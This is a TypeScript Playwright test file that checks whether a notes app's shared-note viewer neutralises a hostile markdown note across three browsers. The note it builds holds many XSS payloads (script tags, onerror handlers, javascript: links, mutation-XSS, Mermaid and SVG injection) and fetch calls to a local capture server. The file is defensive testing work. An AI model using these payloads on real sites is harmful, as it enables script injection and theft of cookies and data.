import { serve } from "@hono/node-server";
import http from "node:http";
import type { AddressInfo } from "node:net";
import { chromium, firefox, webkit, type Browser } from "playwright-core";
import { afterAll, beforeAll, describe, expect, it } from "vitest";
import { makeSite, PNG, shareDb, type Site } from "./shareHelpers.js";

/**
 * 나쁜 노트를 실제 브라우저로 연다. 앱에 로그인한 브라우저로 여는 것까지 본다.
 * 브라우저는 `pnpm --filter @keyring-notes/server exec playwright-core install chromium webkit firefox` 로 받는다.
 */
let s: Site;
let app: ReturnType<typeof serve>;
let base: string;
let out: http.Server;
let X: string;
/** 바깥 서버가 받은 것. 화면이 스스로 보낸 것은 하나도 없어야 한다 */
const hits: string[] = [];
let connections = 0;

const evil = () => `---
secret_prop: PROP-LEAK
---
%% COMMENT-LEAK %%
<!-- HTMLCOMMENT-LEAK -->
<script>window.PWN=1;fetch('${X}/js')</script>
<img src=x onerror="window.PWN=1;fetch('${X}/onerror')">
<img src="${X}/img" alt="바깥">
<img srcset="${X}/srcset 1x" src="data:text/html,x">
<style>@import url(${X}/css);body{background:url(${X}/bg)}</style>
<div style="background:url(${X}/style)" class="side viewer" id="x" onclick="window.PWN=1">스타일</div>
<link rel="preconnect" href="${X}/pre"><link rel="stylesheet" href="${X}/link"><meta http-equiv="refresh" content="0;url=${X}/meta"><base href="${X}/">
<iframe src="${X}/frame" srcdoc="<script>parent.PWN=1</script>"></iframe><object data="${X}/obj"></object><embed src="${X}/embed"><video src="${X}/video" poster="${X}/poster" autoplay></video><audio src="${X}/audio" autoplay></audio>
<form action="${X}/form"><input name="password" type="password"><button>로그인</button></form>
<svg onload="window.PWN=1"><script>window.PWN=1</script><a xlink:href="javascript:PWN=1"><text>a</text></a><use href="${X}/use#a"/></svg>
<math><mtext><table><mglyph><style><!--</style><img title="--&gt;&lt;img src=1 onerror=window.PWN=1&gt;">
</mglyph></table></mtext></math>
<a href="javascript:window.PWN=1">자바스크립트 링크</a> <a href="JaVaScRiPt:window.PWN=1">2</a> <a href="data:text/html,<script>1</script>">3</a> <a href="/api/v1/orgs/default/shares">앱 API</a> <a href="${X}/click">바깥 링크</a>
<table title="<table><img src=x onerror=window.PWN=1>"><tr><td>t</td></tr></table>
<kn-slot data-i="0"></kn-slot>

[md](javascript:window.PWN=1) ![](${X}/mdimg) ![[assets/나쁨.svg]] ![x](assets/나쁨.svg)
[[비밀 노트]] ![[비밀 노트]] [상대](비밀%20노트.md)
$\\href{javascript:window.PWN=1}{x}$ $\\includegraphics{${X}/tex}$ $\\htmlData{x=1}{y}$

\`\`\`mermaid
flowchart LR
  A["<img src=x onerror=window.PWN=1>"] --> B
  click A "javascript:window.PWN=1"
\`\`\`

\`\`\`mermaid
flowchart LR
  P --> I
  I@{ img: "${X}/mermaidimg", label: "x", w: 60, h: 60 }
\`\`\`

\`\`\`mermaid
%%{init: {"securityLevel":"loose","themeCSS":"@import url(${X}/mcss); * {background:url(${X}/mbg)}","htmlLabels":true}}%%
flowchart LR
  Z["<iframe src='${X}/mframe'></iframe><b onclick='window.PWN=1'>z</b>"] --> Q
\`\`\`
`;
const svg = () =>
  `<svg xmlns="http://www.w3.org/2000/svg" onload="window.PWN=1;fetch('${X}/svgjs')" width="60" height="60"><script>fetch('${X}/svgscript')</script><image href="${X}/svgimg" width="9" height="9"/><style>@import url(${X}/svgcss);</style><foreignObject><img xmlns="http://www.w3.org/1999/xhtml" src="${X}/fo"/></foreignObject><rect width="60" height="60"/></svg>`;

beforeAll(async () => {
  out = http.createServer((q, r) => {
    hits.push(`${q.url} referer=${q.headers.referer ?? "-"}`);
    r.setHeader("access-control-allow-origin", "*");
    r.setHeader("content-type", "text/html");
    r.end("<title>바깥</title>");
  });
  out.on("connection", () => connections++);
  await new Promise<void>((r) => out.listen(0, "127.0.0.1", r));
  X = `http://127.0.0.1:${(out.address() as AddressInfo).port}`;
  s = await makeSite((await shareDb()).url, {
    notes: {
      "W/나쁨.md": evil(),
      "W/비밀 노트.md": "TOPSECRET-BODY\n",
      "W/책.md": "![[assets/a.png]] [[W/assets/표.csv]]\n",
      "W/책/장.md": "![[assets/a.png]]\n",
    },
  });
  await s.put("W/assets/나쁨.svg", Buffer.from(svg()));
  await s.put("W/assets/a.png", PNG);
  await s.put("W/assets/표.csv", Buffer.from("a,b\n"));
  await new Promise<void>(
    (r) => (app = serve({ fetch: s.org.app.fetch, hostname: "127.0.0.1", port: 0 }, ({ port }) => ((base = `http://127.0.0.1:${port}`), r()))),
  );
});
afterAll(async () => {
  app?.close();
  out?.close();
  await s?.cleanup();
});

describe.each([
  ["chromium", chromium],
  ["webkit", webkit],
  ["firefox", firefox],
] as const)("%s", (_, type) => {
  let browser: Browser;
  beforeAll(async () => {
    browser = await type.launch();
  });
  afterAll(() => browser?.close());

  it("나쁜 노트가 아무것도 돌리거나 요청하지 못하고, 앱의 쿠키와 API 에 닿지 못한다", async () => {
    const [a] = (await s.list()).filter((x: { path: string }) => x.path === "W/나쁨.md");
    const { address } = a ?? (await s.share("W/나쁨.md"));
    const context = await browser.newContext({ locale: "ko-KR" });
    const [name, value] = s.cookie.split("=") as [string, string];
    await context.addCookies([{ name, value, url: base, httpOnly: true, sameSite: "Strict" }]);
    const page = await context.newPage();
    hits.length = connections = 0;
    await page.goto(base + address);
    // 우리 스크립트는 돈다: 그릴 수 있는 도표가 그려진다
    await page.waitForSelector("article .diagram svg");
    await page.waitForTimeout(1000);

    const seen = await page.evaluate(async () => {
      const attempt = async (f: () => unknown) => {
        try {
          return String(await f());
        } catch {
          return "막힘";
        }
      };
      const w = window as unknown as Record<string, unknown>;
      return {
        ran: w.PWN ?? "없음",
        origin: self.origin,
        cookie: await attempt(() => document.cookie),
        storage: await attempt(() => localStorage.length),
        api: await attempt(() => fetch("/api/v1/orgs/default/shares").then((r) => r.status)),
        inline: await attempt(() => {
          const e = document.createElement("script");
          e.textContent = "window.PWN2=1";
          document.body.append(e);
          return w.PWN2 ?? "안 돔";
        }),
        app: await attempt(async () => {
          const opened = window.open("/");
          // 여는 순간에는 아직 빈 창이다
          await new Promise((r) => setTimeout(r, 500));
          return opened && !opened.closed ? opened.document.title : "막힘";
        }),
        text: document.documentElement.outerHTML,
      };
    });
    expect(seen).toMatchObject({ ran: "없음", origin: "null", storage: "막힘", api: "막힘", inline: "안 돔", app: "막힘" });
    expect(["", "막힘"]).toContain(seen.cookie);
    expect(seen.text).not.toMatch(/TOPSECRET|PROP-LEAK|COMMENT-LEAK|비밀 노트/);
    expect({ hits, connections }).toEqual({ hits: [], connections: 0 });

    const [popup] = await Promise.all([context.waitForEvent("page", { predicate: (p) => !p.url().startsWith(base) }), page.getByText("바깥 링크").click()]);
    await popup.waitForLoadState();
    expect(hits.filter((h) => h.startsWith("/click"))).toEqual(["/click referer=-"]);
    expect(await popup.evaluate(() => window.opener)).toBeNull();
    await context.close();
  });

  it("비밀번호를 입력하면 이미지, 하위 노트, 내려받기, 크게 보기가 된다", async () => {
    const [a] = (await s.list()).filter((x: { path: string }) => x.path === "W/책.md");
    const { address } = a ?? (await s.share("W/책.md", ["W/책/장.md"], { access: "password", password: "바다-1234-abcd" }));
    const page = await browser.newPage({ locale: "ko-KR" });
    await page.goto(base + address);
    expect(await page.title()).toBe("비밀번호가 필요합니다");
    await page.getByLabel("비밀번호").fill("틀린-비밀번호");
    await page.keyboard.press("Enter");
    await page.getByRole("alert").waitFor();
    await page.getByLabel("비밀번호").fill("바다-1234-abcd");
    await page.keyboard.press("Enter");
    await page.waitForSelector("article img");
    const drawn = () => page.waitForFunction(() => document.images[0]!.naturalWidth === 48);
    await drawn();
    const [file] = await Promise.all([page.waitForEvent("download"), page.click("article .file-link")]);
    expect(file.suggestedFilename().normalize("NFC")).toBe("표.csv");
    await page.click("article .zoom");
    expect(await page.locator("dialog").evaluate((d: HTMLDialogElement) => d.open)).toBe(true);
    await page.keyboard.press("Escape");
    expect(await page.locator("dialog").evaluate((d: HTMLDialogElement) => d.open)).toBe(false);
    await page.click(".side a:text('장')");
    await page.waitForFunction(() => document.querySelector("h1")!.textContent === "장");
    await drawn();
    await page.close();
  });
});
